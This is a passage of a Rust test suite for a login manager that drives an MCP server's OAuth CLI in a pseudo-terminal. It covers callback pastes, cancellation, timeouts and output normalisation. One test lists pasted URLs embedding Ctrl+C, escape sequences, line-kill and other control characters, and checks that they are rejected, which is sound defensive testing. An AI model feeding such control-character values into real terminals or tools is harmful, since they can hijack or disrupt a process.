    let before = lock(&updates).len();
    rig.login.submit_callback_url(
        "c1",
        "aib-fixture",
        "http://localhost:2/callback?code=y&state=nope",
    );
    assert_eq!(
        lock(&updates)[before].state,
        McpAuthenticationState::Verifying
    );
    pty.emit_data(&format!("\r\n{spaced}\r\n"));
    assert_eq!(
        last(&updates).state,
        McpAuthenticationState::AwaitingCallback
    );
    assert_eq!(lock(&updates).len(), before + 2);
}

#[tokio::test]
async fn does_not_mistake_the_first_refusal_for_an_answer_to_the_second_paste() {
    let rig = Rig::new();
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;
    rig.login.submit_callback_url(
        "c1",
        "aib-fixture",
        "http://localhost:1/callback?code=x&state=nope",
    );
    pty.emit_data(&format!("\r\n{REJECTION}\r\n"));

    rig.login
        .submit_callback_url("c1", "aib-fixture", REDIRECT_URL);
    pty.emit_data("\x1b[?25l");

    assert_eq!(last(&updates).state, McpAuthenticationState::Verifying);
}

#[tokio::test]
async fn rejects_what_must_not_be_typed_into_the_terminal_and_writes_nothing() {
    let long = format!("http://x/{}", "a".repeat(9000));
    let cases: [(&str, &str); 13] = [
        ("a non-http scheme", "ftp://x/callback?code=1"),
        ("a line break", "http://a/b\nhttp://c/d"),
        ("a carriage return", "http://a/b\rhttp://c/d"),
        ("more than 8192 characters", &long),
        ("text that is not a URL", "not a url"),
        ("an empty paste", "   "),
        ("whitespace inside", "http://a/b c"),
        // The URL parser accepts these (it percent-encodes them), but the raw text is what gets
        // typed, and a terminal turns them into Ctrl+C, an escape sequence or a line kill.
        ("Ctrl+C (ETX)", "http://localhost:1/callback?code=a\x03b"),
        (
            "an escape sequence",
            "http://localhost:1/callback?code=a\x1b[2Jb",
        ),
        (
            "a line kill (NAK)",
            "http://localhost:1/callback?code=a\x15b",
        ),
        ("a NUL", "http://localhost:1/callback?code=a\x00b"),
        ("DEL", "http://localhost:1/callback?code=a\x7fb"),
        (
            "an 8-bit CSI (C1 control)",
            "http://localhost:1/callback?code=a\u{9b}2Jb",
        ),
    ];
    let rig = Rig::new();
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;
    let before = lock(&updates).len();
    for (label, paste) in cases {
        assert!(
            matches!(
                rig.login.submit_callback_url("c1", "aib-fixture", paste),
                SubmitOutcome::Error(_)
            ),
            "{label}"
        );
    }
    // A leading control character is not whitespace to trim.
    assert!(matches!(
        rig.login.submit_callback_url(
            "c1",
            "aib-fixture",
            "\x03http://localhost:1/callback?code=a"
        ),
        SubmitOutcome::Error(_)
    ));
    assert!(pty.writes().is_empty());
    assert_eq!(lock(&updates).len(), before);
}

#[tokio::test]
async fn tells_which_paste_form_is_wanted() {
    let rig = Rig::new();
    rig.start_awaiting(&Who::default()).await;
    assert_eq!(
        rig.login.submit_callback_url("c1", "aib-fixture", "nope"),
        SubmitOutcome::Error("Paste the full redirect address (http://… or https://…).".into())
    );
}

#[tokio::test]
async fn knows_nothing_of_another_connection_or_another_server() {
    let rig = Rig::new();
    let (_, pty) = rig.start_awaiting(&Who::default()).await;
    assert!(matches!(
        rig.login
            .submit_callback_url("c2", "aib-fixture", REDIRECT_URL),
        SubmitOutcome::Error(_)
    ));
    assert!(matches!(
        rig.login.submit_callback_url("c1", "other", REDIRECT_URL),
        SubmitOutcome::Error(_)
    ));
    assert!(pty.writes().is_empty());
}

// --- the process ending ---------------------------------------------------------------------------------------------

#[tokio::test]
async fn reports_a_non_zero_exit_as_failed_with_the_last_lines_of_cli_output_and_the_exit_code() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    let pty = rig.pty(0);
    pty.emit_data("Starting authentication for \"x\"…\r\nsome noise\r\nOops one\r\n\r\nOops two\r\nOops three\r\n");
    pty.emit_exit(1);

    let update = last(&updates);
    assert_eq!(update.state, McpAuthenticationState::Failed);
    assert_eq!(update.exit_code, Some(1));
    assert_eq!(
        update.error.as_deref(),
        Some("Oops one\nOops two\nOops three")
    );
}

#[tokio::test]
async fn keeps_a_pasted_url_and_the_code_in_it_out_of_the_failure_text() {
    let rig = Rig::new();
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;
    rig.login
        .submit_callback_url("c1", "aib-fixture", REDIRECT_URL);
    pty.emit_data(&format!(
        "h{}\r\nToken exchange failed for {REDIRECT_URL}\r\n",
        &REDIRECT_URL[1..]
    ));
    pty.emit_exit(1);

    let update = last(&updates);
    assert_eq!(update.state, McpAuthenticationState::Failed);
    let error = update.error.unwrap();
    assert!(error.contains("Token exchange failed for"));
    assert!(!error.contains("SECRETCODE"));
    assert!(!error.contains("http://"));
}

#[tokio::test]
async fn caps_the_failure_text_at_500_characters_keeping_the_end() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    rig.pty(0)
        .emit_data(&format!("{}\r\nthe real reason\r\n", "x".repeat(900)));
    rig.pty(0).emit_exit(1);
    let error = last(&updates).error.unwrap();
    assert!(error.chars().count() <= 500);
    assert!(error.ends_with("the real reason"));
}

#[tokio::test]
async fn reports_a_non_zero_exit_with_no_output_as_failed_without_text() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    rig.pty(0).emit_exit(3);
    assert_eq!(
        last(&updates),
        AuthStatus {
            name: "aib-fixture".into(),
            state: McpAuthenticationState::Failed,
            working_dir: None,
            url: None,
            error: None,
            exit_code: Some(3),
        }
    );
}

#[tokio::test]
async fn lets_a_new_run_start_once_the_previous_one_ended() {
    let rig = Rig::new();
    rig.start(&Who::default()).await;
    rig.pty(0).emit_exit(0);
    assert_eq!(
        rig.start(&Who::default()).await.1,
        AuthenticateResponse::Started
    );
    assert_eq!(rig.ptys(), 2);
}

// --- cancel and timeout -----------------------------------------------------------------------------------------------

const GRACE: Duration = Duration::from_millis(1500);

fn timings(timeout: Duration) -> LoginTimings {
    LoginTimings {
        timeout,
        cancel_grace: GRACE,
    }
}

#[tokio::test(start_paused = true)]
async fn cancel_reports_cancelled_sends_ctrl_c_and_kills_a_process_that_does_not_leave() {
    let rig = Rig::with(Platform::Unix, timings(MCP_LOGIN_TIMEOUT));
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;

    assert!(rig.login.cancel("c1", "aib-fixture"));

    let update = last(&updates);
    assert_eq!(update.state, McpAuthenticationState::Cancelled);
    assert_eq!(update.url.as_deref(), Some(AUTH_URL));
    assert_eq!(pty.writes(), ["\x03"]);
    assert_eq!(pty.killed(), 0);

    tokio::time::advance(Duration::from_millis(1499)).await;
    settle().await;
    assert_eq!(pty.killed(), 0);
    tokio::time::advance(Duration::from_millis(1)).await;
    settle().await;
    assert_eq!(pty.killed(), 1);

    // The late exit says nothing more.
    let count = lock(&updates).len();
    pty.emit_exit(130);
    assert_eq!(lock(&updates).len(), count);
}

#[tokio::test(start_paused = true)]
async fn does_not_kill_a_process_that_left_on_ctrl_c_and_the_exit_adds_no_update() {
    let rig = Rig::with(Platform::Unix, timings(MCP_LOGIN_TIMEOUT));
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;
    rig.login.cancel("c1", "aib-fixture");
    let count = lock(&updates).len();

    pty.emit_exit(130);
    tokio::time::advance(Duration::from_secs(5)).await;
    settle().await;

    assert_eq!(pty.killed(), 0);
    assert_eq!(lock(&updates).len(), count);
}

#[tokio::test]
async fn cancel_on_nothing_running_returns_false() {
    let rig = Rig::new();
    assert!(!rig.login.cancel("c1", "aib-fixture"));
}

#[tokio::test]
async fn cancelling_twice_only_cancels_once() {
    let rig = Rig::new();
    let (updates, _) = rig.start_awaiting(&Who::default()).await;
    assert!(rig.login.cancel("c1", "aib-fixture"));
    let count = lock(&updates).len();
    assert!(!rig.login.cancel("c1", "aib-fixture"));
    assert_eq!(lock(&updates).len(), count);
}

#[tokio::test(start_paused = true)]
async fn a_cancelled_run_can_be_started_again_and_the_dying_run_does_not_reach_the_new_listener() {
    let rig = Rig::with(Platform::Unix, timings(MCP_LOGIN_TIMEOUT));
    let (_, old_pty) = rig.start_awaiting(&Who::default()).await;
    rig.login.cancel("c1", "aib-fixture");

    let (again, answer) = rig.start(&Who::default()).await;
    assert_eq!(answer, AuthenticateResponse::Started);
    assert_eq!(rig.ptys(), 2);
    // Nothing the dying run does reaches the new run's listener.
    old_pty.emit_data(&format!(
        "Visit this URL to authorize:\r\n  {}{PROMPT}",
        osc8_link()
    ));
    assert_eq!(states(&again), [McpAuthenticationState::Starting]);
}

#[tokio::test(start_paused = true)]
async fn ends_a_run_that_waits_too_long_with_timed_out_and_kills_it() {
    let rig = Rig::with(Platform::Unix, timings(Duration::from_millis(1000)));
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;

    tokio::time::advance(Duration::from_millis(999)).await;
    settle().await;
    assert_eq!(
        last(&updates).state,
        McpAuthenticationState::AwaitingCallback
    );
    tokio::time::advance(Duration::from_millis(1)).await;
    settle().await;

    let update = last(&updates);
    assert_eq!(update.state, McpAuthenticationState::TimedOut);
    assert_eq!(update.url.as_deref(), Some(AUTH_URL));
    assert_eq!(pty.killed(), 1);
    let count = lock(&updates).len();
    pty.emit_exit(1);
    assert_eq!(lock(&updates).len(), count);
}

#[tokio::test(start_paused = true)]
async fn a_timed_out_run_whose_exit_never_comes_is_forgotten_after_the_grace() {
    let rig = Rig::with(Platform::Unix, timings(Duration::from_millis(1000)));
    rig.start_awaiting(&Who::default()).await;
    tokio::time::advance(Duration::from_millis(1000)).await;
    settle().await;
    assert_eq!(rig.login.running(), 1);
    tokio::time::advance(GRACE).await;
    settle().await;
    assert_eq!(rig.login.running(), 0);
}

#[tokio::test(start_paused = true)]
async fn does_not_time_out_a_run_that_already_finished() {
    let rig = Rig::with(Platform::Unix, timings(Duration::from_millis(1000)));
    let (updates, _) = rig.start(&Who::default()).await;
    rig.pty(0).emit_exit(0);
    let count = lock(&updates).len();

    tokio::time::advance(Duration::from_secs(10)).await;
    settle().await;

    assert_eq!(lock(&updates).len(), count);
    assert_eq!(rig.pty(0).killed(), 0);
}

#[test]
fn the_timeout_defaults_to_five_minutes() {
    assert_eq!(MCP_LOGIN_TIMEOUT, Duration::from_secs(5 * 60));
    assert_eq!(LoginTimings::default().timeout, MCP_LOGIN_TIMEOUT);
}

#[tokio::test]
async fn closing_a_connection_kills_its_runs_silently_and_leaves_the_others() {
    let rig = Rig::new();
    let (one, pty_one) = rig.start_awaiting(&who("c1", "a")).await;
    let (two, pty_two) = rig.start_awaiting(&who("c1", "b")).await;
    let (other, pty_other) = rig.start_awaiting(&who("c2", "a")).await;
    let counts = [lock(&one).len(), lock(&two).len(), lock(&other).len()];

    rig.login.cancel_all("c1");

    assert_eq!(pty_one.killed(), 1);
    assert_eq!(pty_two.killed(), 1);
    assert_eq!(pty_other.killed(), 0);
    assert_eq!(
        [lock(&one).len(), lock(&two).len(), lock(&other).len()],
        counts
    );
    // The closed connection's key is free, the other one is still running.
    assert!(!rig.login.cancel("c1", "a"));
    assert!(rig.login.cancel("c2", "a"));
}

#[tokio::test]
async fn killing_everything_at_exit_ends_every_run() {
    let rig = Rig::new();
    let (_, first) = rig.start_awaiting(&who("c1", "a")).await;
    let (_, second) = rig.start_awaiting(&who("c2", "b")).await;
    rig.login.kill_all();
    assert_eq!((first.killed(), second.killed()), (1, 1));
    assert_eq!(rig.login.running(), 0);
}

// --- a connection that closes while its run is still launching ------------------------------------------------------------
//
// The launch is two awaits long (the terminal facility, the launcher) before the process exists. A
// socket that closes inside that window used to find nothing to kill, and the CLI then ran, with its
// loopback listener, until the five-minute timeout.

#[tokio::test]
async fn never_starts_the_cli_when_the_connection_closed_during_the_terminal_lookup() {
    let rig = Rig::new();
    let release = rig.host.hold_load();
    let (updates, start) = rig.start_in_background(&Who::default());
    settle().await;

    rig.login.cancel_all("c1");
    release.send_replace(true);

    let AuthenticateResponse::Error(error) = start.await.unwrap() else {
        panic!("an error");
    };
    assert!(error.contains("cancelled"), "{error}");
    assert!(rig.spawns().is_empty());
    assert_eq!(rig.ptys(), 0);
    assert!(lock(&updates).is_empty());
    // Nothing was registered: there is no run to cancel, and the key is free.
    assert!(!rig.login.cancel("c1", "aib-fixture"));
}

#[tokio::test]
async fn never_starts_the_cli_when_the_connection_closed_during_the_launcher_lookup() {
    let rig = Rig::new();
    let release = rig.host.hold_launcher();
    let (updates, start) = rig.start_in_background(&Who::default());
    settle().await;

    rig.login.cancel_all("c1");
    release.send_replace(true);

    assert!(
        matches!(start.await.unwrap(), AuthenticateResponse::Error(e) if e.contains("cancelled"))
    );
    assert!(rig.spawns().is_empty());
    assert!(lock(&updates).is_empty());
}

#[tokio::test]
async fn never_starts_the_cli_when_the_run_is_cancelled_before_it_has_started() {
    let rig = Rig::new();
    let release = rig.host.hold_load();
    let (updates, start) = rig.start_in_background(&Who::default());
    settle().await;

    assert!(!rig.login.cancel("c1", "aib-fixture"));
    release.send_replace(true);

    assert!(
        matches!(start.await.unwrap(), AuthenticateResponse::Error(e) if e.contains("cancelled"))
    );
    assert!(rig.spawns().is_empty());
    assert!(lock(&updates).is_empty());
}

#[tokio::test]
async fn leaves_the_launch_of_another_connection_or_another_server_alone() {
    let rig = Rig::new();
    let release = rig.host.hold_load();
    let (_, closed) = rig.start_in_background(&who("c1", "aib-fixture"));
    let (_, other_connection) = rig.start_in_background(&who("c2", "aib-fixture"));
    let (_, other_server) = rig.start_in_background(&who("c1", "other"));
    settle().await;

    rig.login.cancel_all("c3");
    rig.login.cancel("c1", "aib-fixture");
    release.send_replace(true);

    assert!(matches!(
        closed.await.unwrap(),
        AuthenticateResponse::Error(_)
    ));
    assert_eq!(
        other_connection.await.unwrap(),
        AuthenticateResponse::Started
    );
    assert_eq!(other_server.await.unwrap(), AuthenticateResponse::Started);
    assert_eq!(rig.ptys(), 2);
}

#[tokio::test]
async fn forgets_the_cancellation_once_the_launch_ended_so_the_same_server_can_start_again() {
    let rig = Rig::new();
    let release = rig.host.hold_load();
    let (_, first) = rig.start_in_background(&Who::default());
    settle().await;
    rig.login.cancel_all("c1");
    release.send_replace(true);
    first.await.unwrap();

    assert_eq!(
        rig.start(&Who::default()).await.1,
        AuthenticateResponse::Started
    );
    assert_eq!(rig.ptys(), 1);
}

#[tokio::test]
async fn keeps_no_cancellation_for_a_connection_that_had_nothing_launching() {
    let rig = Rig::new();
    rig.login.cancel_all("c1");
    rig.login.cancel("c1", "aib-fixture");
    assert_eq!(
        rig.start(&Who::default()).await.1,
        AuthenticateResponse::Started
    );
    assert_eq!(rig.ptys(), 1);
}

// --- a second start for the same server -----------------------------------------------------------------------------------------

#[tokio::test]
async fn a_second_start_re_reports_the_current_state_to_its_listener_and_does_not_spawn_again() {
    let rig = Rig::new();
    let (first, pty) = rig.start_awaiting(&Who::default()).await;
    let count = lock(&first).len();

    let (again, answer) = rig.start(&Who::default()).await;
    assert_eq!(answer, AuthenticateResponse::Started);

    assert_eq!(rig.ptys(), 1);
    assert_eq!(pty.killed(), 0);
    // The new listener takes over and hears the current state, with the URL.
    assert_eq!(
        *lock(&again),
        [AuthStatus {
            name: "aib-fixture".into(),
            state: McpAuthenticationState::AwaitingCallback,
            working_dir: None,
            url: Some(AUTH_URL.into()),
            error: None,
            exit_code: None,
        }]
    );
    assert_eq!(lock(&first).len(), count);
}

#[tokio::test]
async fn a_second_start_while_waiting_after_a_refusal_repeats_the_refusal() {
    let rig = Rig::new();
    let (_, pty) = rig.start_awaiting(&Who::default()).await;
    rig.login.submit_callback_url(
        "c1",
        "aib-fixture",
        "http://localhost:1/callback?code=x&state=nope",
    );
    pty.emit_data(&format!("\r\n{REJECTION}\r\n"));

    let (again, _) = rig.start(&Who::default()).await;
    let update = last(&again);
    assert_eq!(update.state, McpAuthenticationState::AwaitingCallback);
    assert!(update
        .error
        .unwrap()
        .contains("doesn't look like a redirect URL"));
}

#[tokio::test]
async fn keeps_two_quick_starts_down_to_one_spawn() {
    let rig = Rig::new();
    let (_, a) = rig.start_in_background(&Who::default());
    let (_, b) = rig.start_in_background(&Who::default());
    assert_eq!(a.await.unwrap(), AuthenticateResponse::Started);
    assert_eq!(b.await.unwrap(), AuthenticateResponse::Started);
    assert_eq!(rig.ptys(), 1);
}

#[tokio::test]
async fn two_starts_that_overlap_in_the_launch_share_it() {
    let rig = Rig::new();
    let release = rig.host.hold_load();
    let (_, a) = rig.start_in_background(&Who::default());
    settle().await;
    let (joined, b) = rig.start_in_background(&Who::default());
    settle().await;
    release.send_replace(true);
    assert_eq!(a.await.unwrap(), AuthenticateResponse::Started);
    assert_eq!(b.await.unwrap(), AuthenticateResponse::Started);
    assert_eq!(rig.ptys(), 1);
    // The one that joined the launch hears the state of the run it joined.
    assert_eq!(states(&joined), [McpAuthenticationState::Starting]);
}

#[tokio::test]
async fn runs_different_servers_and_different_connections_side_by_side() {
    let rig = Rig::new();
    rig.start(&who("c1", "a")).await;
    rig.start(&who("c1", "b")).await;
    rig.start(&who("c2", "a")).await;
    assert_eq!(rig.ptys(), 3);
}

// --- the text of a terminal --------------------------------------------------------------------------------------------------------

#[test]
fn normalising_drops_links_and_titles_turns_moves_into_text_and_removes_other_escapes() {
    assert_eq!(normalize_pty_text("a\x1b]0;title\x07b"), "ab");
    assert_eq!(normalize_pty_text("a\x1b]8;;http://x\x1b\\b"), "ab");
    assert_eq!(normalize_pty_text("a\x1b[3Cb\x1b[Cc\x1b[0Cd"), "a   b c d");
    assert_eq!(
        normalize_pty_text("a\x1b[6;1Hb\x1b[2Jc\x1b[1;31md\x1b[m"),
        "a\nbcd"
    );
    assert_eq!(normalize_pty_text("a\r\nb\rc"), "a\nb\nc");
    // An escape sequence still being received at the end is dropped.
    assert_eq!(normalize_pty_text("a\x1b[12"), "a");
    assert_eq!(normalize_pty_text("a\x1b]8;id=1;http://x"), "a");
    assert_eq!(normalize_pty_text("a\x1b"), "a");
}

#[test]
fn a_cursor_move_forward_is_capped() {
    assert_eq!(normalize_pty_text("\x1b[99999C").chars().count(), 1000);
}

#[test]
fn the_status_payload_carries_only_what_is_there_in_the_order_node_built_it() {
    let status = AuthStatus {
        name: "n".into(),
        state: McpAuthenticationState::Failed,
        working_dir: Some("/w".into()),
        url: Some("http://u".into()),
        error: Some("e".into()),
        exit_code: Some(2),
    };
    let payload = status.to_payload();
    let keys: Vec<&str> = payload.keys().map(String::as_str).collect();
    assert_eq!(
        keys,
        ["name", "state", "workingDir", "url", "error", "exitCode"]
    );
    let bare = AuthStatus {
        working_dir: None,
        url: None,
        error: None,
        exit_code: None,
        ..status
    };
    assert_eq!(
        Value::Object(bare.to_payload()),
        serde_json::json!({ "name": "n", "state": "failed" })
    );
}

#[test]
fn the_answers_have_the_shapes_the_ui_reads() {
    use serde_json::json;
    assert_eq!(
        Value::Object(AuthenticateResponse::Started.to_payload()),
        json!({ "status": "started" })
    );
    assert_eq!(
        Value::Object(
            AuthenticateResponse::TerminalRequired {
                command: "c".into(),
                reason: "r".into()
            }
            .to_payload()
        ),
        json!({ "status": "terminal-required", "command": "c", "reason": "r" })
    );
    assert_eq!(
        Value::Object(AuthenticateResponse::Error("e".into()).to_payload()),
        json!({ "status": "error", "error": "e" })
    );
    assert_eq!(
        Value::Object(SubmitOutcome::Ok.to_payload()),
        json!({ "status": "ok" })
    );
    assert_eq!(
        Value::Object(SubmitOutcome::Error("e".into()).to_payload()),
        json!({ "status": "error", "error": "e" })
    );
}
